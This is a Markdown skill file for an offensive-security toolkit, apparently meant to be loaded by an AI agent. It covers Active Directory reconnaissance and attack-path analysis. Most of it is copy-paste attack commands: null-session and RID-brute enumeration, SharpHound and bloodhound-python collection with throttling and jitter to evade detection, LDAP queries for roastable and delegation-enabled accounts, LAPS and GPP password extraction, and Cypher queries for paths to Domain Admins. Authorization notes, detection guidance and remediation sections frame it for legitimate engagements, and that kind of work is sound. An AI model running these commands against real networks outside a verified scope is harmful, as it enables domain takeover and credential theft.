---
name: godmode-ad-recon
description: "Active Directory domain enumeration and attack-path analysis for authorized internal engagements: collect the graph with BloodHound CE / SharpHound / bloodhound-python / RustHound, enumerate with PowerView, ldapsearch, ldapdomaindump, ADExplorer, and NetExec, then map users, groups, computers, ACLs, GPOs, trusts, sessions, LAPS, gMSA/dMSA, SPNs, and delegation. Covers authenticated and unauthenticated LDAP, SYSVOL/GPP, null/guest sessions, Cypher attack-path queries, and OPSEC-aware collection. Load when you have a foothold or any domain credential and need to understand the domain, find privilege-escalation paths, or pick the next AD technique."
version: "1.2.0"
last_verified: "2026-12-25"
category: active-directory
surface: "On-prem Active Directory"
severity: high
difficulty: intermediate
triggers:
  - "active directory enumeration"
  - "bloodhound"
  - "sharphound"
  - "domain recon"
  - "powerview"
  - "ldapsearch domain"
  - "attack path analysis"
  - "enumerate domain users groups"
  - "ad delegation enumeration"
  - "find privilege escalation path ad"
tags:
  - active-directory
  - enumeration
  - bloodhound
  - ldap
  - attack-paths
mitre:
  - T1087.002
  - T1069.002
  - T1018
  - T1482
  - T1615
  - T1033
  - T1016
cwe:
  - CWE-284
tools:
  - bloodhound-ce
  - sharphound
  - bloodhound-python
  - powerview
  - netexec
  - ldapsearch
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-kerberoasting
  - godmode-asreproasting
  - godmode-ad-acl-abuse
  - godmode-adcs-abuse
  - godmode-delegation-abuse
  - godmode-netexec
authorization: required
sources:
  - title: "BloodHound Community Edition — Documentation"
    url: "https://bloodhound.specterops.io/"
    kind: docs
  - title: "BloodHound CE v8 Launches with OpenGraph"
    url: "https://specterops.io/blog/2025/07/29/bloodhound-community-edition-v8-launches-with-opengraph/"
    date: "2025-07"
    kind: blog
  - title: "SharpHound — Collector documentation"
    url: "https://bloodhound.specterops.io/collect-data/ce-collection/sharphound"
    kind: docs
  - title: "bloodhound-python (BloodHound.py) collector"
    url: "https://github.com/dirkjanm/BloodHound.py"
    kind: tool
  - title: "PowerSploit/PowerView — ApiVersion of AD enumeration"
    url: "https://github.com/PowerShellMafia/PowerSploit/blob/master/Recon/PowerView.ps1"
    kind: tool
  - title: "The Hacker Recipes — Active Directory recon"
    url: "https://www.thehacker.recipes/ad/recon/"
    kind: research
  - title: "HackTricks — Active Directory Methodology"
    url: "https://book.hacktricks.xyz/windows-hardening/active-directory-methodology"
    kind: research
  - title: "NetExec — Official wiki"
    url: "https://www.netexec.wiki/"
    kind: docs
  - title: "SharpHound CE — collection method flags"
    url: "https://bloodhound.specterops.io/collect-data/ce-collection/sharphound-flags"
    kind: docs
  - title: "SecuraBV — Timeroast (computer-account hash via MS-SNTP)"
    url: "https://github.com/SecuraBV/Timeroast"
    kind: tool
  - title: "Akamai — BadSuccessor (dMSA abuse, CVE-2025-53779)"
    url: "https://www.akamai.com/blog/security-research/abusing-dmsa-for-privilege-escalation-in-active-directory"
    date: "2025-05"
    kind: research
---

# Active Directory Recon & Attack-Path Analysis

AD compromise is rarely a single exploit — it is a graph-traversal problem. The domain is a web of users, groups, computers, ACLs, GPOs, sessions, and trusts, and your job is to collect that graph completely, then find the shortest path from where you stand to Domain/Enterprise Admin or the data in scope. Everything else in the AD skill set (Kerberoasting, ACL abuse, ADCS, delegation, DCSync) depends on the picture you build here.

> **Authorization:** LDAP sweeps, SharpHound collection, and session enumeration are noisy and touch every DC and often every host. Only run inside a written, authorized scope with agreed rules of engagement. Collect the minimum needed to prove paths; do not exfiltrate directory data beyond scope. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Establish identity context** — anonymous/null, guest, a low-priv user, or a machine account. Each unlocks more LDAP.
2. **Fix the basics** — domain FQDN, DCs, domain SID, functional level, time skew (Kerberos needs <5 min), naming contexts.
3. **Bulk-collect the graph** with SharpHound (CE build, Windows) or bloodhound-ce-python/NetExec `--bloodhound` (Linux). Prefer one thorough authenticated run.
4. **Enumerate targeted objects** you will act on — SPNs, AS-REP-roastable accounts, delegation, ADCS templates, LAPS, gMSA/dMSA, GPOs, trusts.
5. **Analyze in BloodHound** — mark owned nodes, run built-in and custom Cypher, read shortest paths to high-value targets.
6. **Pick the next technique** from the path (→ Kerberoasting / ACL abuse / ADCS / delegation / DCSync skills) and record evidence.

---

## Identity Context & First Contact

What you can read scales with your identity. Establish it before deciding tooling.

```bash
# Unauthenticated: can we read anything? (null / anonymous bind)
ldapsearch -x -H ldap://DC_IP -s base -b "" namingContexts defaultNamingContext
nxc smb DC_IP -u '' -p ''                      # null session
nxc smb DC_IP -u 'guest' -p ''                 # guest
nxc ldap DC_IP -u '' -p '' --query "(objectClass=*)" ""   # anonymous LDAP read?

# RID cycling when null SMB is allowed but LDAP is locked down
nxc smb DC_IP -u 'guest' -p '' --rid-brute 10000
```

Decision tree from first contact:

- **Null LDAP read works** → you can enumerate without creds. Rare on hardened DCs, common on legacy.
- **SMB null/guest works** → RID-brute for a user list, then spray / AS-REP roast (`godmode-asreproasting`).
- **You have any domain credential** (even a low-priv service account or a machine account `HOST$`) → do a full authenticated BloodHound run. This is the single highest-value action.

Baseline facts you always want:

```bash
# Domain + DC discovery from an unjoined Linux box
nxc smb DC_IP                                  # hostname, domain, OS, signing, SMBv1
nslookup -type=SRV _ldap._tcp.dc._msdcs.<domain>
# From a domain-joined Windows host
nltest /dsgetdc:<domain>
Get-ADDomain; Get-ADForest                     # if RSAT present
([ADSI]'LDAP://RootDSE').Get('defaultNamingContext')
```

Domain SID (needed later for golden tickets, ADCS `-sid`, etc.):

```bash
nxc smb DC_IP -u user -p pass --lsa 2>/dev/null   # or:
lookupsid.py '<domain>/user:pass@DC_IP' 0 | head
```

---

## Bulk Graph Collection (BloodHound)

BloodHound Community Edition (CE) is the standard; the legacy Python/Electron "BloodHound Legacy" is deprecated. CE 8.0 (Jul 2025) added **OpenGraph** — arbitrary identity attack paths beyond AD/Entra (GitHub, Snowflake, MSSQL, custom collectors) — and 170+ curated queries. Match your **collector output version to the ingest version**: use SharpHound (CE build) on Windows and **bloodhound-ce-python** (pip package `bloodhound-ce`) on Linux. The legacy `bloodhound-python` package produces the BloodHound 4.2/4.3 schema and will not ingest into CE.

### Windows collection — SharpHound

```powershell
# Full collection (all methods) — thorough, noisier
.\SharpHound.exe -c All --zipfilename loot
# OPSEC-aware: skip session loops / avoid touching every host repeatedly
.\SharpHound.exe -c DCOnly                       # LDAP-only from a DC's perspective; very quiet
.\SharpHound.exe -c Group,LocalAdmin,Session,Trusts,ACL,Container,GPOLocalGroup
# Throttle to blend in
.\SharpHound.exe -c All --Throttle 1000 --Jitter 30   # ms delay + % jitter between requests
# Loop sessions over time to catch admins logging in
.\SharpHound.exe -c Session --Loop --Loopduration 02:00:00 --Loopinterval 00:05:00
```

`-c DCOnly` pulls objects, groups, ACLs, trusts, GPOs from the DC via LDAP **without touching member hosts** — the quietest useful collection. Add `Session`/`LocalAdmin` later and only where needed, because those enumerate every workstation/server (loud, and generates auth events on each).

### Linux / remote collection — bloodhound-python & NetExec

```bash
# For BloodHound CE install `bloodhound-ce` and run bloodhound-ce-python (pure-LDAP, no Windows needed).
# The legacy `bloodhound-python` package emits the BloodHound 4.2/4.3 schema, which CE will NOT ingest.
bloodhound-ce-python -u user -p 'pass' -d domain.local -dc dc.domain.local -ns DC_IP \
  -c All --zip
# Kerberos auth + LDAPS (quieter, avoids some signing issues)
bloodhound-ce-python -u user -k -d domain.local -dc dc.domain.local -c DCOnly --use-ldaps

# NetExec can trigger a BloodHound-schema LDAP collection in one line
nxc ldap DC_IP -u user -p 'pass' --bloodhound --collection All --dns-server DC_IP
```

`-c DCOnly` in bloodhound-ce-python is the Linux equivalent of the quiet LDAP-only run. Install legacy and CE in separate venvs/pipx (only one `bloodhound`/`bloodhound-ce` can be installed at a time). `RustHound-CE` is a faster Rust collector with the same CE schema if performance matters on large domains.

### Offline / snapshot collection — ADExplorer

Sysinternals **ADExplorer** takes a full offline snapshot of the directory (one authenticated LDAP pull, then analyze offline — no repeated DC chatter). Convert with `ADExplorerSnapshot.py` into BloodHound JSON. This is excellent OPSEC: one connection, then all analysis is local.

```bash
# After taking an .dat snapshot in ADExplorer GUI:
ADExplorerSnapshot.py snapshot.dat -o ./bh_json   # -> BloodHound CE ingestible JSON
```

### Ingest & mark owned

Upload the ZIP/JSON in the BloodHound CE web UI (Administration → File Ingest). **Mark every node you control as Owned** and high-value targets as High Value — pathfinding is only useful once the graph knows where you start and where you want to go.

---

## Targeted LDAP Enumeration

BloodHound misses some object attributes and point-in-time detail. Pull these directly.

### PowerView (Windows, in-memory)

```powershell
Import-Module .\PowerView.ps1
Get-Domain; Get-DomainController; Get-DomainPolicy        # password policy, lockout
Get-DomainUser -Properties samaccountname,description,memberof | ft
Get-DomainUser -SPN | select samaccountname,serviceprincipalname      # kerberoastable
Get-DomainUser -PreauthNotRequired                        # AS-REP roastable
Get-DomainComputer -Unconstrained                         # unconstrained delegation
Get-DomainComputer -TrustedToAuth                         # constrained delegation
Get-DomainObjectAcl -Identity "Domain Admins" -ResolveGUIDs   # who can edit DAs
Find-InterestingDomainAcl -ResolveGUIDs                   # dangerous ACEs across domain
Get-DomainGPO | select displayname,gpcfilesyspath
Get-DomainTrust; Get-ForestTrust
Find-DomainShare -CheckShareAccess                        # readable shares
Get-NetSession -ComputerName <srv>                        # logged-on users (session hunting)
```

### ldapsearch / Linux equivalents

```bash
# Dump everything your creds can read (great for grep)
ldapsearch -x -H ldap://DC_IP -D 'user@domain.local' -w 'pass' \
  -b 'DC=domain,DC=local' '(objectClass=*)' > ldap_all.txt

# Kerberoastable accounts
ldapsearch ... '(&(objectClass=user)(servicePrincipalName=*))' sAMAccountName servicePrincipalName
# AS-REP roastable (DONT_REQ_PREAUTH = 0x400000 = 4194304)
ldapsearch ... '(userAccountControl:1.2.840.113556.1.4.803:=4194304)' sAMAccountName
# Unconstrained delegation (TRUSTED_FOR_DELEGATION = 0x80000 = 524288)
ldapsearch ... '(userAccountControl:1.2.840.113556.1.4.803:=524288)' sAMAccountName
# Passwords / secrets hiding in description fields (classic quick win)
ldapsearch ... '(objectClass=user)' description | grep -i -E 'pass|pwd|cred'
# ldapdomaindump: structured HTML/JSON of users, groups, computers, policies
ldapdomaindump -u 'domain.local\user' -p 'pass' DC_IP
```

### Key `userAccountControl` bits (OID `1.2.840.113556.1.4.803` = bitwise AND)

| UAC flag | Value | Meaning / why you care |
|---|---|---|
| `DONT_REQ_PREAUTH` | 4194304 | AS-REP roastable (`godmode-asreproasting`) |
| `TRUSTED_FOR_DELEGATION` | 524288 | Unconstrained delegation (`godmode-delegation-abuse`) |
| `NOT_DELEGATED` ("sensitive") | 1048576 | Account protected from delegation |
| `DONT_EXPIRE_PASSWORD` | 65536 | Stale service account — often weak password |
| `PASSWD_NOTREQD` | 32 | May allow blank password |
| `WORKSTATION_TRUST_ACCOUNT` | 4096 | Computer account |

---

## High-Value Objects Checklist

Enumerate these explicitly — each maps to a dedicated technique skill.

- **SPNs** on user accounts → Kerberoasting (`godmode-kerberoasting`).
- **No-preauth users** → AS-REP roasting (`godmode-asreproasting`).
- **Dangerous ACEs** (GenericAll/Write, WriteDACL, WriteOwner, AddMember, ForceChangePassword, `WriteProperty` on `msDS-KeyCredentialLink`) → `godmode-ad-acl-abuse`.
- **ADCS**: run `certipy find -vulnerable` → `godmode-adcs-abuse`.
- **Delegation**: unconstrained / constrained / RBCD (`msDS-AllowedToActOnBehalfOfOtherIdentity`) → `godmode-delegation-abuse`.
- **LAPS**: readable `ms-Mcs-AdmPwd` / `msLAPS-Password` → local admin passwords.

```powershell
Get-DomainComputer -LDAPFilter '(ms-Mcs-AdmPwd=*)' -Properties ms-mcs-admpwd,name
# NetExec LAPS module:
# nxc ldap DC_IP -u user -p pass -M laps
```

- **gMSA / dMSA**: readable `msDS-ManagedPassword` (gMSAdumper) and `dMSA` objects (Server 2025 — BadSuccessor privesc, CVE-2025-53779, see `godmode-ad-persistence`/privesc).
- **GPOs & SYSVOL**: GPP `cpassword` in `Groups.xml` (AES key is public → instant plaintext), startup scripts, mapped creds.

```bash
# SYSVOL GPP cpassword sweep (legacy but still found)
nxc smb DC_IP -u user -p pass -M gpp_password -M gpp_autologin
# Manual: grep SYSVOL for cpassword, then decrypt with gpp-decrypt
```

- **Trusts**: enumerate every trust direction/transitivity — cross-domain and cross-forest paths are frequent escalation routes.

```powershell
Get-DomainTrust -API
nltest /domain_trusts /all_trusts
# Linux:
# nxc ldap DC_IP -u user -p pass -M enum_trusts
```

---

## Analyzing Paths in BloodHound (Cypher)

Built-in queries ("Shortest paths to Domain Admins", "Find all Kerberoastable accounts", "Dangerous rights for Domain Users") cover the common cases. Custom Cypher finds the rest.

```cypher
// Shortest path from any Owned node to Domain Admins
MATCH p=shortestPath((o {owned:true})-[*1..]->(g:Group))
WHERE g.name STARTS WITH "DOMAIN ADMINS@" RETURN p

// Who can read GMSA/LAPS passwords?
MATCH p=(n)-[:ReadGMSAPassword|ReadLAPSPassword]->(c:Computer) RETURN p

// Kerberoastable users with a path to high value
MATCH (u:User {hasspn:true}) RETURN u.name, u.serviceprincipalnames

// Shadow Credentials opportunities: who can write msDS-KeyCredentialLink
MATCH p=(n)-[:AddKeyCredentialLink]->(t) RETURN p

// Computers with unconstrained delegation (coercion targets)
MATCH (c:Computer {unconstraineddelegation:true}) RETURN c.name
```

Workflow: mark Owned → run "Shortest Path to Domain Admins" from owned → inspect each edge (BloodHound explains the abuse + gives the exact tooling) → execute with the matching GodMode skill → mark newly owned node → repeat.

---

## Command Arsenal

The commands above cover the common flow. The **full, copy-paste arsenal** — first-contact/RID-cycling, the complete SharpHound/bloodhound-python/RustHound/ADExplorer collection-method matrix, PowerView + ldapsearch + ldapdomaindump targeted enumeration (SPN/no-preauth/delegation/RBCD/ACL/GPO/LAPS/gMSA/dMSA/trusts), the `userAccountControl` bit table, high-value object sweeps, and the BloodHound Cypher pack — is in [`arsenal.md`](arsenal.md). Load it when you need the full set.

## Bypass Playbook / OPSEC

Collection stealth is the whole game: pull the graph while generating the least directory (4662/1644) and host (session/SAMR) telemetry, and avoid honeytokens. The full playbook — the collection-method noise ladder, what each step trips on the DC, honeytoken fingerprinting, LDAPS/channel-binding gating, and credential-less recon (RID cycling, Timeroasting, GPP cpassword) — is in [`bypasses.md`](bypasses.md).

---

## Current Techniques & Recent CVEs

Keep this table dated and sourced; refresh on every `last_verified` bump.

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2025-07 | **BloodHound CE v8 + OpenGraph** — model non-AD identity systems (GitHub/Snowflake/MSSQL) as attack-path nodes; 170+ curated queries | CE 8.0+ | SpecterOps blog; fold cloud/app identity into the same graph |
| 2025-08 | **SharpHound CE methods `CertServices` + `WebClientService`** — collect ADCS objects and which hosts run WebClient (NTLM-relay/WebDAV coercion targets) in the graph | CE collectors | SpecterOps SharpHound flags docs |
| 2025-05 | **BadSuccessor** (dMSA abuse, CVE-2025-53779, Server 2025) — recon = find OUs with create-child + existing `dMSA` objects / `msDS-ManagedAccountPrecededByLink` | Server 2025 DCs | Akamai; patched 2025-08-12 (verify DCs patched) — see `godmode-ad-persistence` |
| 2025+ | **Timeroasting** (MS-SNTP) — unauthenticated NTP request with a computer-account RID returns a hash-derived MAC (hashcat **31300**) | Any DC | credential-less computer-account enumeration; occasionally cracks legacy accounts (SecuraBV) |
| 2022 | **noPac** (CVE-2021-42278 + CVE-2021-42287) — recon machine accounts with `ms-DS-MachineAccountQuota>0` | Unpatched DCs | enables sAMAccountName spoofing → DA |
| ongoing | **RID cycling via guest/null** when LDAP is locked | Legacy/misconfigured | NetExec `--rid-brute`; builds user lists for roasting/spray |
| ongoing | **GPP cpassword in SYSVOL** | Any domain with legacy GPP | AES key is published; instant plaintext |

Verify every CVE and affected version against the vendor advisory before reporting — never cite a CVE number from memory.

---

## Proving Impact (Safe PoC)

- The deliverable from recon is usually a **BloodHound attack-path graph** screenshot (Owned → Domain Admins) plus the specific abusable edges, not a domain takeover. That alone is a reportable high-severity finding.
- For "we can read secrets" findings, extract **one** LAPS password / GPP cpassword / description-field credential as proof, redact it in the report, and note the blast radius — do not dump every machine's local admin password.
- Save raw collector output (ZIP/snapshot) as evidence; note collection timestamp and the identity used.

---

## Detection / Defender View

- **LDAP telemetry:** SharpHound/bloodhound-python generate large bursts of LDAP queries — especially `(objectClass=*)` subtree pulls and ACL reads. Enable **Directory Service Access auditing** (Event ID **4662** on object reads with property GUIDs) and watch for a single principal reading ACLs across thousands of objects. Microsoft's LDAP query logging / **Event 1644** (expensive/inefficient searches) and ETW `Microsoft-Windows-LDAP-Client` catch bulk enumeration.
- **Session hunting:** `NetSessionEnum`/`NetWkstaUserEnum` against many hosts, and SAMR (`4661`/`4624` bursts) stand out. BloodHound's `Session`/`LocalAdmin` collection is far louder than `DCOnly`.
- **Honeytokens:** a decoy user with a fake SPN or `DONT_REQ_PREAUTH` set, or a honeypot computer, lights up when a roaster/collector touches it — high-fidelity alert.
- **Null/guest & RID cycling:** anonymous LDAP binds and `SAMR` RID enumeration from a guest session (watch Event **4798**/**4799** for group membership enumeration).
- **Anti-collection:** DCs with **LDAP channel binding + signing** enforced reject unsigned/clear LDAP; "Protected Users" and tiered admin reduce what any single creds can see.
- **BloodHound-side defense:** blue teams run the *same* graph (BloodHound Enterprise / Privilege Zones) to find and cut the paths you would use.

## Remediation

- **Tiered administration** (AD tier model / Privileged Access Model): Tier 0 accounts never log on to Tier 1/2 hosts, killing most derivative-admin session paths.
- **Prune ACLs:** remove non-admin `GenericAll/WriteDACL/WriteOwner` on privileged objects; audit with BloodHound before and after.
- **Disable anonymous/guest LDAP & SMB**; enforce **LDAP signing + channel binding**; enable **SMB signing**.
- **Clean SYSVOL** of GPP cpassword and credentials; migrate GPP-set passwords to LAPS.
- **Set `ms-DS-MachineAccountQuota = 0`** (blocks noPac, RBCD-via-new-computer, shadow-credential machine creation).
- **Protected Users group** + "Account is sensitive and cannot be delegated" for Tier 0; monitor and restrict directory-read scope.

## Engagement Cheatsheet

```bash
# 1. First contact / context
nxc smb DC_IP -u '' -p ''                               # null
nxc smb DC_IP -u guest -p '' --rid-brute 10000          # user list if null-ok
# 2. Quiet full graph (one authenticated, DC-only pull)
bloodhound-ce-python -u user -p pass -d domain.local -dc dc.domain.local -ns DC_IP -c DCOnly --zip
#    or Windows:  .\SharpHound.exe -c DCOnly
# 3. Targeted high-value objects
nxc ldap DC_IP -u user -p pass --kerberoasting kr.txt --asreproast ar.txt
nxc ldap DC_IP -u user -p pass -M laps -M maq -M enum_trusts
certipy find -u user@domain.local -p pass -dc-ip DC_IP -vulnerable -stdout
# 4. Analyze in BloodHound CE: mark Owned -> Shortest Path to Domain Admins
# 5. Execute the abuse via the matching godmode-* skill; record evidence
```

## Pitfalls & OPSEC

- **Match collector to ingest version.** A legacy SharpHound ZIP will not ingest cleanly into BloodHound CE and wastes a loud collection run.
- **`-c All` touches every host.** Prefer `DCOnly` first; add `Session`/`LocalAdmin` only where the path needs it. ADExplorer snapshot = one connection, offline analysis = quietest.
- **Kerberos time skew** >5 min breaks `-k`/ticket auth — sync to the DC (`ntpdate`/`rdate`) before Kerberos collection.
- **LDAPS vs LDAP:** if signing/channel-binding is enforced, plain LDAP binds fail — use `--use-ldaps`/`-k`.
- **Stale data lies.** Sessions and group membership change; re-collect `Session` over a loop to catch admin logons rather than trusting one snapshot.
- **Don't over-collect.** Dumping the entire directory to disk is both loud and a scope/data-handling risk — collect what proves the paths in scope.

## Key References

- ATT&CK: T1087.002 (domain account discovery), T1069.002 (domain groups), T1018 (remote system discovery), T1482 (domain trust discovery), T1615 (group policy discovery), T1033, T1016.
- BloodHound CE docs — https://bloodhound.specterops.io/ ; v8 OpenGraph — https://specterops.io/blog/2025/07/29/bloodhound-community-edition-v8-launches-with-opengraph/
- SharpHound collection — https://bloodhound.specterops.io/collect-data/ce-collection/sharphound
- bloodhound-ce-python (pip `bloodhound-ce`) / legacy bloodhound-python — https://github.com/dirkjanm/BloodHound.py
- PowerView — https://github.com/PowerShellMafia/PowerSploit
- The Hacker Recipes (AD recon) — https://www.thehacker.recipes/ad/recon/
- HackTricks AD methodology — https://book.hacktricks.xyz/windows-hardening/active-directory-methodology
- NetExec wiki — https://www.netexec.wiki/
- SharpHound CE collection flags — https://bloodhound.specterops.io/collect-data/ce-collection/sharphound-flags
- SecuraBV Timeroast — https://github.com/SecuraBV/Timeroast
- Companion files: [`arsenal.md`](arsenal.md) (full enumeration set + Cypher), [`bypasses.md`](bypasses.md) (collection stealth).
